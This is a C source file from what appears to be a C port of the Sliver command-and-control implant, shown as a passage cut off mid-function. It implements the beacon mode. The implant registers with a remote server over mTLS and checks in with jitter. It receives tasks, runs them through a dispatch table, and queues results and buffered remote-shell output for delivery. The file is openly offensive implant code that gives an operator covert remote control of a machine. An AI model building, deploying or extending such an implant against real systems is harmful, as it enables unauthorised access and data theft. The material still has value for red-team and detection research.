/* src/modes/beacon.c - beacon scheduler (register + periodic check-in).
 *
 * Shares everything below the link with the session scheduler: the channel
 * (mTLS + MUX/1 + yamux + signed frames), the envelope codecs, the RPC dispatch
 * table and every handler. The only differences are lifecycle and timing:
 *
 *   register : connect -> BeaconRegister -> short grace -> close
 *   check-in : connect -> BeaconTasks(pending results) -> [recv tasks] -> close
 *              -> sleep(interval + jitter)
 *
 * Results produced by a check-in are queued and delivered by the next one, which
 * mirrors the Go implant (a result-only check-in does not wait for a reply).
 */
#include "sliver/implant.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/channel.h"
#include "sliver/config.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/proto.h"
#include "sliver/rpc.h"
#include "sliver/runtime.h"

#define SLIVER_BEACON_MAX_PENDING 64
/* Give the server time to consume a frame before the session is torn down; the
 * Go beacon does Send then Sleep(1s) for the same reason. */
#define SLIVER_BEACON_GRACE_MS 1000u
/* A poll channel without a long poll can answer "nothing yet" before the server
 * has staged the reply for this check-in (DNS). Retry a few times on the same
 * channel: the session's queue dies with it. */
#define SLIVER_BEACON_POLL_ATTEMPTS 4
#define SLIVER_BEACON_POLL_RETRY_MS 400u
#define SLIVER_BEACON_DEFAULT_INTERVAL_NS 60000000000LL

/* --- pending result queue ------------------------------------------------ */
/* One bounded queue with two kinds of producer:
 *
 *   check-in loop  : RPC results. Must NEVER block - it is the only thread that
 *                    drains the queue, so blocking here is a self deadlock.
 *   shell reader   : TunnelData frames. MUST block when the queue is full:
 *                    dropping a frame leaves a hole in the tunnel's sequence
 *                    numbering, which the peer can never recover from (it waits
 *                    for the missing sequence forever).
 *
 * So backpressure only ever parks a producer thread; the check-in loop keeps
 * draining once per interval and wakes the producer after each drop. */
static sliver_buf_t g_pending[SLIVER_BEACON_MAX_PENDING];
/* Delivery attempts per slot: a frame the transport refuses (or that does not fit)
 * must not sit at the head forever and block every later result. */
static unsigned g_pending_attempts[SLIVER_BEACON_MAX_PENDING];
/* 1 = RPC/task result, 0 = buffered shell output. RPC results may evict shell frames
 * when the queue is full: a shell burst must not starve command results. */
static unsigned char g_pending_kind[SLIVER_BEACON_MAX_PENDING];
#define SLIVER_BEACON_MAX_ATTEMPTS 3u
static size_t g_pending_count = 0;
static sliver_mutex_t *g_pending_lock = NULL;
static sliver_cond_t *g_pending_space = NULL; /* signalled after a drain */
static volatile int g_pending_stop = 0;

static void pending_init(void) {
  if (g_pending_lock == NULL) {
    g_pending_lock = sliver_mutex_create();
  }
  if (g_pending_space == NULL) {
    g_pending_space = sliver_cond_create();
  }
}

/* Takes ownership of env on success. Never blocks: for RPC results. */
static int pending_push(sliver_buf_t *env) {
  int rc = -1;
  if (g_pending_lock != NULL) {
    sliver_mutex_lock(g_pending_lock);
  }
  if (g_pending_count < SLIVER_BEACON_MAX_PENDING) {
    g_pending[g_pending_count] = *env;
    g_pending_attempts[g_pending_count] = 0;
    g_pending_kind[g_pending_count] = 1; /* RPC / task result */
    g_pending_count++;
    rc = 0;
  } else {
    /* Full of shell output: an RPC result still gets in by evicting the oldest
     * buffered shell frame, so a shell burst cannot starve command results. */
    size_t i;
    size_t victim = g_pending_count;
    for (i = 0; i < g_pending_count; ++i) {
      if (g_pending_kind[i] == 0) {
        victim = i;
        break;
      }
    }
    if (victim < g_pending_count) {
      LOG_WARN("beacon: queue full of shell output, dropping %u bytes to queue an RPC result",
               (unsigned)g_pending[victim].len);
      sliver_buf_free(&g_pending[victim]);
      if (victim + 1 < g_pending_count) {
        memmove(&g_pending[victim], &g_pending[victim + 1],
                (g_pending_count - victim - 1) * sizeof(g_pending[0]));
        memmove(&g_pending_attempts[victim], &g_pending_attempts[victim + 1],
                (g_pending_count - victim - 1) * sizeof(g_pending_attempts[0]));
        memmove(&g_pending_kind[victim], &g_pending_kind[victim + 1],
                (g_pending_count - victim - 1) * sizeof(g_pending_kind[0]));
      }
      g_pending_count--;
      g_pending[g_pending_count] = *env;
      g_pending_attempts[g_pending_count] = 0;
      g_pending_kind[g_pending_count] = 1;
      g_pending_count++;
      rc = 0;
    }
  }
  if (g_pending_lock != NULL) {
    sliver_mutex_unlock(g_pending_lock);
  }
  return rc;
}

/* Takes ownership of env on success. Waits while the queue is full: this is the
 * backpressure path used by the shell reader thread only. Returns -1 when the
 * queue is shutting down or no condition variable is available. */
static int pending_push_blocking(sliver_buf_t *env) {
  if (g_pending_lock == NULL || g_pending_space == NULL) {
    return pending_push(env);
  }
  sliver_mutex_lock(g_pending_lock);
  while (g_pending_count >= SLIVER_BEACON_MAX_PENDING && !g_pending_stop) {
    if (sliver_cond_wait(g_pending_space, g_pending_lock) != 0) {
      /* No usable wait primitive: fail instead of spinning at 100% CPU. */
      sliver_mutex_unlock(g_pending_lock);
      return -1;
    }
  }
  if (g_pending_stop || g_pending_count >= SLIVER_BEACON_MAX_PENDING) {
    sliver_mutex_unlock(g_pending_lock);
    return -1;
  }
  g_pending[g_pending_count] = *env;
  g_pending_attempts[g_pending_count] = 0;
  g_pending_kind[g_pending_count] = 0; /* buffered shell output */
  g_pending_count++;
  sliver_mutex_unlock(g_pending_lock);
  return 0;
}

static size_t pending_count(void) {
  size_t n;
  if (g_pending_lock != NULL) {
    sliver_mutex_lock(g_pending_lock);
  }
  n = g_pending_count;
  if (g_pending_lock != NULL) {
    sliver_mutex_unlock(g_pending_lock);
  }
  return n;
}

/* Copies the oldest `max` envelopes out under the lock. The encoder used to read
 * g_pending[] directly, which raced with a producer appending a new frame. */
static size_t pending_take(sliver_buf_t *out, size_t max) {
  size_t n;
  if (out == NULL || max == 0) {
    return 0;
  }
  if (g_pending_lock != NULL) {
    sliver_mutex_lock(g_pending_lock);
  }
  n = g_pending_count < max ? g_pending_count : max;
  if (n != 0) {
    memcpy(out, &g_pending[0], n * sizeof(g_pending[0]));
  }
  if (g_pending_lock != NULL) {
    sliver_mutex_unlock(g_pending_lock);
  }
  return n;
}

/* Charges one failed delivery attempt to the first `n` frames and drops the ones that
 * exhausted their budget. Returns how many frames were evicted. Called after a failed
 * send: keeping them forever would make every later check-in retry the same batch. */
static size_t pending_note_failure(size_t n) {
  size_t evicted = 0;
  size_t i;

  if (g_pending_lock != NULL) {
    sliver_mutex_lock(g_pending_lock);
  }
  if (n > g_pending_count) {
    n = g_pending_count;
  }
  for (i = 0; i < n; ++i) {
    g_pending_attempts[i]++;
  }
  while (g_pending_count > 0 && g_pending_attempts[0] >= SLIVER_BEACON_MAX_ATTEMPTS) {
    LOG_ERROR("beacon: dropping a result after %u failed deliveries (%u bytes)",
              (unsigned)g_pending_attempts[0], (unsigned)g_pending[0].len);
    sliver_buf_free(&g_pending[0]);
    if (g_pending_count > 1) {
      memmove(&g_pending[0], &g_pending[1], (g_pending_count - 1) * sizeof(g_pending[0]));
      memmove(&g_pending_attempts[0], &g_pending_attempts[1],
              (g_pending_count - 1) * sizeof(g_pending_attempts[0]));
      memmove(&g_pending_kind[0], &g_pending_kind[1],
              (g_pending_count - 1) * sizeof(g_pending_kind[0]));
    }
    g_pending_count--;
    evicted++;
  }
  if (evicted != 0 && g_pending_space != NULL) {
    sliver_cond_broadcast(g_pending_space);
  }
  if (g_pending_lock != NULL) {
    sliver_mutex_unlock(g_pending_lock);
  }
  return evicted;
}

/* Replaces an oversized frame with a small Response.Err frame of the same id/type:
 * the transport cannot carry the original, and silently dropping it would leave the
 * server waiting for an RPC that never answers. Returns 0 when `out` holds the
 * replacement, -1 when the frame cannot even be decoded (caller drops it). */
static int pending_shrink_frame(const sliver_buf_t *env, size_t limit, sliver_buf_t *out) {
  sliver_envelope_t parsed;

  (void)limit; /* the replacement is always small; kept for callers that pass a budget */
  sliver_buf_t body;

  if (env == NULL || out == NULL) {
    return -1;
  }
  sliver_buf_init(out);
  if (sliver_envelope_decode(env->data, env->len, &parsed) != 0) {
    return -1;
  }
  sliver_buf_init(&body);
  if (sliver_empty_response_encode(&body,
                                   "result too large for this transport; redirect it to a "
                                   "file and download, or filter it on the target") != 0) {
    sliver_buf_free(&body);
    return -1;
  }
  if (sliver_envelope_encode(out, parsed.id, parsed.type, body.data, body.len) != 0) {
    sliver_buf_free(&body);
    sliver_buf_free(out);
    return -1;
  }
  sliver_buf_free(&body);
  LOG_WARN("beacon: frame %u bytes > transport budget %u, sent an error reply instead",
           (unsigned)env->len, (unsigned)limit);
  return 0;
}

/* Drops the first n entries (they were just delivered) and wakes the producers
 * parked on the backpressure condition. */
static void pending_drop(size_t n) {
  size_t i;
  if (g_pending_lock != NULL) {
    sliver_mutex_lock(g_pending_lock);
  }
  if (n > g_pending_count) {
    n = g_pending_count;
  }
  for (i = 0; i < n; ++i) {
    sliver_buf_free(&g_pending[i]);
  }
  if (n < g_pending_count) {
    memmove(&g_pending[0], &g_pending[n], (g_pending_count - n) * sizeof(g_pending[0]));
    memmove(&g_pending_attempts[0], &g_pending_attempts[n],
            (g_pending_count - n) * sizeof(g_pending_attempts[0]));
    memmove(&g_pending_kind[0], &g_pending_kind[n],
            (g_pending_count - n) * sizeof(g_pending_kind[0]));
  }
  g_pending_count -= n;
  if (n != 0 && g_pending_space != NULL) {
    sliver_cond_broadcast(g_pending_space);
  }
  if (g_pending_lock != NULL) {
    sliver_mutex_unlock(g_pending_lock);
  }
}

/* Releases parked producers (process teardown). */
static void pending_stop(void) {
  if (g_pending_lock != NULL) {
    sliver_mutex_lock(g_pending_lock);
  }
  g_pending_stop = 1;
  if (g_pending_space != NULL) {
    sliver_cond_broadcast(g_pending_space);
  }
  if (g_pending_lock != NULL) {
    sliver_mutex_unlock(g_pending_lock);
  }
}

/* rpc sender: background handlers (execute) only enqueue here. Never touches the
 * link, so a worker finishing after the connection closed is harmless. */
static int beacon_rpc_send(int64_t envelope_id, uint32_t type, const void *data, size_t len) {
  sliver_buf_t env;
  sliver_buf_init(&env);
  if (sliver_envelope_encode(&env, envelope_id, type, data, len) != 0) {
    sliver_buf_free(&env);
    return -1;
  }
  if (pending_push(&env) != 0) {
    sliver_buf_free(&env);
    return -1;
  }
  return 0;
}

/* Shell sender for beacon mode: builds a TunnelData envelope and queues it with
 * backpressure. Called from the shell reader thread only, so parking here is
 * exactly the intended behaviour (the child's stdout pipe fills up and the child
 * blocks, instead of us dropping frames or buffering without bound). */
static int beacon_shell_send(uint32_t type, const void *data, size_t len) {
  sliver_buf_t env;
  sliver_buf_init(&env);
  if (sliver_envelope_encode(&env, 0, type, data, len) != 0) {
    sliver_buf_free(&env);
    return -1;
  }
  if (pending_push_blocking(&env) != 0) {
    sliver_buf_free(&env);
    return -1;
  }
  return 0;
}

/* --- helpers ------------------------------------------------------------- */
static uint64_t beacon_rand_u64(void) {
  static uint64_t seed = 0;
  if (seed == 0) {
    seed = sliver_now_ms() | 1u;
  }
  seed ^= seed << 13;
  seed ^= seed >> 7;
  seed ^= seed << 17;
  return seed;
}

/* Random RFC 4122 v4 UUID. The server parses BeaconRegister.ID and
 * Register.Uuid as UUIDs without a fallback (unlike the session handler), and
 * build_id is the implant name at build time, so a random id is required. */
static void uuid4_generate(char *out, size_t cap) {
  static const char hex[] = "0123456789abcdef";
  char buf[37];
  int i;

  if (out == NULL || cap < 37) {
    return;
  }
  for (i = 0; i < 36; ++i) {
    uint64_t r = beacon_rand_u64();
    buf[i] = (i == 8 || i == 13 || i == 18 || i == 23) ? '-' : hex[r & 0xf];
  }
  buf[14] = '4';                                /* version 4 */
  buf[19] = hex[8 + (beacon_rand_u64() & 0x3)]; /* variant 8..b */
  buf[36] = '\0';
  (void)snprintf(out, cap, "%s", buf);
}

/* --- task worker ---------------------------------------------------------
 * The dispatch loop must never run a handler inline: a result the current check-in cannot deliver used to
 * block the loop, and every task queued behind it stopped executing. Handlers now run on one worker
 * thread (serial, like before) while the loop keeps polling. */
#define SLIVER_BEACON_TASKQ 8

typedef struct {
  int64_t id;
  uint32_t type;
  unsigned char *data;
  size_t data_len;
} beacon_task_t;

static beacon_task_t g_taskq[SLIVER_BEACON_TASKQ];
static int g_taskq_head = 0;
static int g_taskq_count = 0;
static sliver_mutex_t *g_taskq_lock = NULL;
static sliver_cond_t *g_taskq_cond = NULL;
static int g_taskq_started = 0;

static void beacon_run_task(const sliver_envelope_t *task);

static void beacon_worker(void *arg) {
  (void)arg;
  for (;;) {
    beacon_task_t job;
    sliver_envelope_t env;
    memset(&job, 0, sizeof(job));
    int have = 0;

    if (g_taskq_lock != NULL) {
      sliver_mutex_lock(g_taskq_lock);
    }
    while (!have) {
      if (g_pending_stop) {
        if (g_taskq_lock != NULL) {
          sliver_mutex_unlock(g_taskq_lock);
        }
        return;
      }
      if (g_taskq_count > 0) {
        job = g_taskq[g_taskq_head];
        g_taskq_head = (g_taskq_head + 1) % SLIVER_BEACON_TASKQ;
        g_taskq_count--;
        have = 1;
      } else {
        /* No task yet: release the lock and sleep briefly rather than waiting on the condition, so this
         * worker cannot miss a wake-up that arrives between the check and the wait. */
        if (g_taskq_lock != NULL) {
          sliver_mutex_unlock(g_taskq_lock);
        }
        sliver_sleep_ms(10);
        if (g_taskq_lock != NULL) {
          sliver_mutex_lock(g_taskq_lock);
        }
      }
    }
    if (g_taskq_lock != NULL) {
      sliver_mutex_unlock(g_taskq_lock);
    }

    memset(&env, 0, sizeof(env));
    env.id = job.id;
    env.type = job.type;
    env.data = job.data;
    env.data_len = job.data_len;
    beacon_run_task(&env);
    free(job.data);
  }
}

static void beacon_enqueue_task(const sliver_envelope_t *task) {
  unsigned char *copy = NULL;

  if (task->data_len != 0) {
    copy = (unsigned char *)malloc(task->data_len);
    if (copy == NULL) {
      LOG_WARN("beacon: out of memory copying a %u byte task, dropping it", (unsigned)task->data_len);
      return;
    }
    memcpy(copy, task->data, task->data_len);
  }
  if (g_taskq_lock == NULL) {
    g_taskq_lock = sliver_mutex_create();
  }
  if (g_taskq_cond == NULL) {
    g_taskq_cond = sliver_cond_create();
  }
  if (!g_taskq_started) {
    sliver_thread_t *th = sliver_thread_create(beacon_worker, NULL);
    if (th != NULL) {
      sliver_thread_detach(th);
      g_taskq_started = 1;
    }
  }
  if (g_taskq_lock != NULL) {
    sliver_mutex_lock(g_taskq_lock);
  }
  if (g_taskq_count >= SLIVER_BEACON_TASKQ) {
    if (g_taskq_lock != NULL) {
      sliver_mutex_unlock(g_taskq_lock);
    }
    LOG_WARN("beacon: task queue full, dropping a %u byte task", (unsigned)task->data_len);
    free(copy);
    return;
  }
  {
    int slot = (g_taskq_head + g_taskq_count) % SLIVER_BEACON_TASKQ;
    g_taskq[slot].id = task->id;
    g_taskq[slot].type = task->type;
    g_taskq[slot].data = copy;
    g_taskq[slot].data_len = task->data_len;
    g_taskq_count++;
  }
  if (g_taskq_lock != NULL) {
    sliver_mutex_unlock(g_taskq_lock);
  }
}

static void beacon_run_task(const sliver_envelope_t *task) {
  sliver_rpc_result_t result;
  memset(&result, 0, sizeof(result));
  sliver_rpc_dispatch(task, &result);
  if (result.handled && !result.no_response) {
    sliver_buf_t env;
    sliver_buf_init(&env);
    if (sliver_envelope_encode(&env, task->id, result.resp_type, result.message.data,
                               result.message.len) == 0) {
      if (pending_push(&env) != 0) {
        LOG_WARN("beacon: pending queue full, dropping a result");
        sliver_buf_free(&env);
      }
    } else {
      sliver_buf_free(&env);
    }
  } else if (!result.handled) {
    LOG_WARN("beacon: unsupported task type %u", task->type);
  }
  sliver_rpc_result_free(&result);
}

/* Entry point used by the check-in loop: never runs a handler inline. */
static void beacon_dispatch_task(const sliver_envelope_t *task) { beacon_enqueue_task(task); }

/* One check-in round trip. Returns 0 on success. */
static int64_t beacon_next_checkin_now(void) {
  long long interval_ns = sliver_runtime_beacon_interval_ns();
  long long jitter_ns = sliver_runtime_beacon_jitter_ns();
  long long total = interval_ns + (jitter_ns > 0 ? jitter_ns : 0);

  if (total <= 0) {
    total = SLIVER_BEACON_DEFAULT_INTERVAL_NS;
  }
  return total / 1000000000LL;
}

/* `next_in` is the value the server handed back last round (0 when it did not); it
 * wins for one round, otherwise the cadence is recomputed from the runtime settings
 * so a Reconfigure takes effect. */
static int beacon_checkin(const sliver_session_config_t *cfg, const char *id,
                          int64_t *next_in) {
  sliver_channel_t *ch = NULL;
  char err[256];
  size_t to_send;
  sliver_buf_t batch[SLIVER_BEACON_MAX_PENDING];
  int rc = 0;
  /* The value the server handed back last round wins once; otherwise the cadence is
   * recomputed so a Reconfigure takes effect instead of drifting forever. */
  int64_t next_checkin = (*next_in > 0) ? *next_in : beacon_next_checkin_now();

  err[0] = '\0';
  if (sliver_channel_dial(cfg->url, cfg->host, cfg->port, cfg->ca_pem, cfg->cert_pem, cfg->key_pem,
                          cfg->age_private_key, cfg->server_minisign_pubkey, &ch, err,
                          sizeof(err)) != 0) {
    LOG_WARN("beacon: connect failed: %s", err);
    return -1;
  }
  /* Same per-transport budget the session path sets: a DNS reply cannot exceed
   * ~48 KiB, and an oversized one should fail fast instead of timing out. */
  sliver_rpc_set_reply_limit(ch->max_envelope);

  /* Snapshot the queue: producers may append while the encoder runs. */
  memset(batch, 0, sizeof(batch));
  to_send = pending_take(batch, SLIVER_BEACON_MAX_PENDING);
  {
    sliver_buf_t tasks_env;
    sliver_buf_t env;
    sliver_buf_t replaced[SLIVER_BEACON_MAX_PENDING];
    size_t replaced_count = 0;
    size_t i;

    memset(replaced, 0, sizeof(replaced));
    /* A frame the transport cannot carry would otherwise sit at the head of the
     * queue forever and block every later result: replace it with a small error
     * reply of the same id/type (the queue keeps the original and frees it on drop;
     * we only free the replacements we allocated). */
    if (ch->max_envelope != 0) {
      for (i = 0; i < to_send; ++i) {
        if (batch[i].len > ch->max_envelope) {
          sliver_buf_t shrunk;
          if (pending_shrink_frame(&batch[i], ch->max_envelope, &shrunk) == 0) {
            batch[i] = shrunk;
            replaced[replaced_count++] = shrunk;
          }
        }
      }
    }
    sliver_buf_init(&tasks_env);
    sliver_buf_init(&env);
    if (sliver_beacon_tasks_encode(&tasks_env, id, next_checkin, batch, to_send) == 0 &&
        sliver_envelope_encode(&env, 0, SLIVER_MSG_BEACON_TASKS, tasks_env.data,
                               tasks_env.len) == 0) {
      if (ch->send(ch, env.data, env.len) == 0) {
        pending_drop(to_send);
        LOG_DEBUG("beacon: check-in sent (%u results)", (unsigned)to_send);
      } else {
        /* Keep the frames, but charge the attempt: a result the transport refuses
         * three times is dropped instead of pinning the queue for the whole run. */
        size_t evicted = pending_note_failure(to_send);
        LOG_WARN("beacon: check-in send failed (%u results pending, %u evicted)",
                 (unsigned)pending_count(), (unsigned)evicted);
        (void)evicted; /* the log above may compile out; keep the value "used" */
      }
    }
    for (i = 0; i < replaced_count; ++i) {
      sliver_buf_free(&replaced[i]);
    }
    sliver_buf_free(&tasks_env);
    sliver_buf_free(&env);
  }

  /* A result-only check-in does not wait for tasks (Go behaviour). Poll channels
   * without a long poll (DNS) return "nothing yet" before the server has finished
   * staging the reply for this very check-in, so retry briefly on the same
   * channel before giving up - closing the channel drops that session's queue. */
  if (to_send == 0) {
    int attempt;
    /* A STREAM channel (mtls/wg) blocks in recv with no timeout, and the server
     * sends exactly one reply per task-less check-in. Looping there hung the beacon
     * forever after the first check-in: it never reached the next sleep, so tasks
     * staged later were never fetched (online, but no task ever executed). Only a
     * POLL channel (http/dns) needs the retry loop, because its reply may not be
     * staged yet when the request returns. */
    int attempts = ch->kind == SLIVER_CHANNEL_POLL ? SLIVER_BEACON_POLL_ATTEMPTS : 1;
    for (attempt = 0; attempt < attempts; ++attempt) {
      sliver_buf_t reply;
      sliver_envelope_t env_resp;
      int got_tasks = 0;
      sliver_buf_init(&reply);
      if (ch->recv(ch, &reply) == 0 && reply.len != 0 &&
          sliver_envelope_decode(reply.data, reply.len, &env_resp) == 0 &&
          env_resp.type == SLIVER_MSG_BEACON_TASKS) {
        char bid[64];
        int64_t next = 0;
        sliver_envelope_t tasks[SLIVER_BEACON_MAX_PENDING];
        size_t task_count = 0;
        if (sliver_beacon_tasks_decode(env_resp.data, env_resp.data_len, bid, sizeof(bid), &next,
                                       tasks, sizeof(tasks) / sizeof(tasks[0]),
                                       &task_count) == 0) {
          size_t i;
          if (task_count != 0) {
            LOG_DEBUG("beacon: %u task(s) received", (unsigned)task_count);
          }
          if (next > 0) {
            *next_in = next; /* the server paces the next round */
          } else {
            *next_in = 0;
          }
          for (i = 0; i < task_count; ++i) {
            beacon_dispatch_task(&tasks[i]);
          }
          got_tasks = task_count != 0;
        }
      }
      sliver_buf_free(&reply);
      if (got_tasks) {
        break;
      }
      if (attempt + 1 < attempts) {
        sliver_sleep_ms(SLIVER_BEACON_POLL_RETRY_MS);
      }
    }
  }

  rc = 0;
  sliver_sleep_ms(SLIVER_BEACON_GRACE_MS);
  /* Release any producer parked on the backpressure condition: without this a
   * shell reader stays blocked forever when the beacon loop exits. */
  pending_stop();
  sliver_channel_free(ch);
  return rc;
}

/* --- queue selftest ------------------------------------------------------ */
static volatile int g_block_done = 0;
static int g_block_rc = -2;

static void selftest_blocking_producer(void *arg) {
  sliver_buf_t *env = (sliver_buf_t *)arg;
  int rc = pending_push_blocking(env);
  if (rc != 0) {
    sliver_buf_free(env); /* the queue did not take ownership */
  }
  g_block_rc = rc;
  g_block_done = 1;
}

/* Deterministic check of the backpressure contract (no network): the queue holds
 * exactly SLIVER_BEACON_MAX_PENDING frames, a blocking producer parks instead of
 * dropping, a drain wakes it in FIFO order, and pending_stop() releases a parked
 * producer instead of letting the process hang on shutdown. */
int sliver_beacon_queue_selftest(void) {
  size_t i;
  int failures = 0;

  pending_init();
  if (pending_count() != 0) {
    LOG_ERROR("beacon queue selftest: queue is not empty at start");
    return 1;
  }

  /* 1) fill exactly to the limit with non-blocking pushes (RPC result path) */
  for (i = 0; i < SLIVER_BEACON_MAX_PENDING; ++i) {
    sliver_buf_t env;
    sliver_buf_init(&env);
    if (sliver_envelope_encode(&env, (int64_t)i, SLIVER_MSG_TUNNEL_DATA, "q", 1) != 0) {
      LOG_ERROR("beacon queue selftest: encode failed");
      return 1;
    }
    if (pending_push(&env) != 0) {
      LOG_ERROR("beacon queue selftest: push %u failed before the limit", (unsigned)i);
      sliver_buf_free(&env);
      return 1;
    }
  }
  if (pending_count() != SLIVER_BEACON_MAX_PENDING) {
    LOG_ERROR("beacon queue selftest: count %u != %u", (unsigned)pending_count(),
              (unsigned)SLIVER_BEACON_MAX_PENDING);
    failures++;
  }

  /* 2) the non-blocking producer is rejected instead of growing the queue */
  {
    sliver_buf_t extra;
    sliver_buf_init(&extra);
    if (sliver_envelope_encode(&extra, 0, SLIVER_MSG_TUNNEL_DATA, "x", 1) == 0) {
      if (pending_push(&extra) == 0) {
        LOG_ERROR("beacon queue selftest: non-blocking push exceeded the limit");
        failures++;
      }
      sliver_buf_free(&extra);
    }
  }

  /* 3) a blocking producer (shell reader path) parks on the full queue and is
   *    released by a drain; what comes out is in FIFO order. */
  {
    sliver_buf_t env;
    sliver_thread_t *th;
    sliver_buf_t drained[SLIVER_BEACON_MAX_PENDING];
    size_t got;
    sliver_buf_init(&env);
    if (sliver_envelope_encode(&env, 999, SLIVER_MSG_TUNNEL_DATA, "z", 1) != 0) {
      LOG_ERROR("beacon queue selftest: encode failed");
      return 1;
    }
    g_block_done = 0;
    g_block_rc = -2;
    th = sliver_thread_create(selftest_blocking_producer, &env);
    if (th == NULL) {
      LOG_ERROR("beacon queue selftest: cannot start the producer thread");
      sliver_buf_free(&env);
      return 1;
    }
    sliver_sleep_ms(150);
    if (g_block_done != 0) {
      LOG_ERROR("beacon queue selftest: producer did not park on a full queue");
      failures++;
    }
    memset(drained, 0, sizeof(drained));
    got = pending_take(drained, SLIVER_BEACON_MAX_PENDING);
    if (got != SLIVER_BEACON_MAX_PENDING) {
      LOG_ERROR("beacon queue selftest: take returned %u", (unsigned)got);
      failures++;
    }
    for (i = 0; i < got; ++i) {
      sliver_envelope_t decoded;
      if (sliver_envelope_decode(drained[i].data, drained[i].len, &decoded) != 0 ||
          decoded.id != (int64_t)i) {
        LOG_ERROR("beacon queue selftest: FIFO order broken at %u", (unsigned)i);
        failures++;
        break;
      }
    }
    pending_drop(got);
    sliver_thread_join(th);
    if (g_block_done != 1 || g_block_rc != 0) {
      LOG_ERROR("beacon queue selftest: parked producer was not released (done=%d rc=%d)",
                g_block_done, g_block_rc);
      failures++;
    }
    if (pending_count() != 1) {
      LOG_ERROR("beacon queue selftest: queued %u after the drain, expected 1",
                (unsigned)pending_count());
      failures++;
    }
    pending_drop(pending_count());
  }

  /* 4) pending_stop() releases a parked producer (shutdown path). */
  {
    sliver_buf_t env;
    sliver_thread_t *th;
    for (i = 0; i < SLIVER_BEACON_MAX_PENDING; ++i) {
      sliver_buf_init(&env);
      if (sliver_envelope_encode(&env, (int64_t)i, SLIVER_MSG_TUNNEL_DATA, "s", 1) == 0) {
        (void)pending_push(&env);
        sliver_buf_free(&env);
      }
    }
    sliver_buf_init(&env);
    if (sliver_envelope_encode(&env, 1000, SLIVER_MSG_TUNNEL_DATA, "s", 1) == 0) {
      g_block_done = 0;
      g_block_rc = -2;
      th = sliver_thread_create(selftest_blocking_producer, &env);
      if (th != NULL) {
        sliver_sleep_ms(100);
        pending_stop();
        sliver_thread_join(th);
        if (g_block_done != 1 || g_block_rc != -1) {
          LOG_ERROR("beacon queue selftest: stop did not fail the producer (done=%d rc=%d)",
                    g_block_done, g_block_rc);
          failures++;
        }
      } else {
        sliver_buf_free(&env);
      }
    }
    pending_drop(pending_count());
  }

  /* 5) a frame the transport keeps refusing is evicted instead of pinning the head of
   * the queue (the field symptom was "beacon online but no results ever arrive"). */
  {
    sliver_buf_t env;
    size_t evicted;

    sliver_buf_init(&env);
    if (sliver_envelope_encode(&env, 2000, SLIVER_MSG_TUNNEL_DATA, "e", 1) == 0) {
      if (pending_push(&env) != 0) {
        LOG_ERROR("beacon queue selftest: push for the eviction case failed");
        failures++;
      } else {
        evicted = pending_note_failure(1);
        if (evicted != 0 || pending_count() != 1) {
          LOG_ERROR("beacon queue selftest: evicted after 1 attempt (evicted=%u left=%u)",
                    (unsigned)evicted, (unsigned)pending_count());
          failures++;
        }
        evicted = pending_note_failure(1);
        if (evicted != 0 || pending_count() != 1) {
          LOG_ERROR("beacon queue selftest: evicted after 2 attempts (evicted=%u left=%u)",
                    (unsigned)evicted, (unsigned)pending_count());
          failures++;
        }
        evicted = pending_note_failure(1);
        if (evicted != 1 || pending_count() != 0) {
          LOG_ERROR("beacon queue selftest: not evicted after 3 attempts (evicted=%u left=%u)",
                    (unsigned)evicted, (unsigned)pending_count());
          failures++;
        }
        pending_drop(pending_count());
      }
    }
  }

  if (failures == 0) {
    LOG_INFO("beacon queue selftest: ok (limit %u frames, backpressure + FIFO + stop + "
             "eviction)",
             (unsigned)SLIVER_BEACON_MAX_PENDING);
  }
  return failures == 0 ? 0 : 1;
}

int sliver_beacon_run(const char *argv0) {
  sliver_session_config_t cfg;
  char host[256];
  char instance_id[37];
  long long interval_ns = sliver_config_beacon_interval_ns();
  long long jitter_ns = sliver_config_beacon_jitter_ns();
  int64_t next_checkin;
  const char *id;

  if (sliver_session_config_build(&cfg, host, sizeof(host), argv0) != 0) {
    return -1;
  }
  if (interval_ns <= 0) {
    interval_ns = SLIVER_BEACON_DEFAULT_INTERVAL_NS;
  }

  /* One id per beacon instance, used for BeaconRegister.ID and Register.Uuid. */
  uuid4_generate(instance_id, sizeof(instance_id));
  id = instance_id;
  (void)snprintf(cfg.reg.uuid, sizeof(cfg.reg.uuid), "%s", instance_id);
  (void)snprintf(cfg.reg.active_c2, sizeof(cfg.reg.active_c2), "mtls://%s:%u", cfg.host,
                 (unsigned)cfg.port);
  cfg.reg.reconnect_interval = interval_ns;
  next_checkin = interval_ns / 1000000000LL;

  pending_init();
  sliver_rpc_set_sender(beacon_rpc_send);
  /* No duplex link, so tunnels and port forwarding stay refused; a shell is
   * allowed because its frames are queued and delivered on later check-ins
   * (SLIVER_CAP_SHELL_BUFFERED gates exactly that). */
  sliver_shell_set_sender(beacon_shell_send);
  sliver_socks_set_sender(beacon_shell_send);
  sliver_rpc_set_capabilities(SLIVER_CAP_SHELL_BUFFERED);

  /* Register once. */
  {
    sliver_channel_t *ch = NULL;
    char err[256];
    int sent = -1;
    err[0] = '\0';
    if (sliver_channel_dial(cfg.url, cfg.host, cfg.port, cfg.ca_pem, cfg.cert_pem, cfg.key_pem,
                            cfg.age_private_key, cfg.server_minisign_pubkey, &ch, err,
                            sizeof(err)) == 0) {
      sliver_buf_t payload;
      sliver_buf_t env;
      sliver_buf_init(&payload);
      sliver_buf_init(&env);
      if (sliver_beacon_register_encode(&payload, id, interval_ns, jitter_ns, &cfg.reg,
                                        next_checkin) == 0 &&
          sliver_envelope_encode(&env, 0, SLIVER_MSG_BEACON_REGISTER, payload.data,
                                 payload.len) == 0) {
        sent = ch->send(ch, env.data, env.len);
      }
      sliver_buf_free(&payload);
      sliver_buf_free(&env);
      sliver_sleep_ms(SLIVER_BEACON_GRACE_MS);
      pending_stop();
      sliver_channel_free(ch);
      /* Only claim success when the frame actually reached the server: a channel
       * that dials fine but cannot transmit must not look like a registration. */
      if (sent == 0) {
        LOG_INFO("beacon: registered (%s)", id);
      } else {
        LOG_WARN("beacon: register send failed (%s)", cfg.url);
      }
    } else {
      LOG_WARN("beacon: register failed: %s", err);
    }
  }

  /* Check-in loop. */
  for (;;) {
    /* Re-read every iteration: ReconfigureReq can change both while online. */
    long long cur_interval_ns = sliver_runtime_beacon_interval_ns();
    long long cur_jitter_ns = sliver_runtime_beacon_jitter_ns();
    uint64_t sleep_ms = (uint64_t)(cur_interval_ns / 1000000LL);
    if (cur_jitter_ns > 0) {
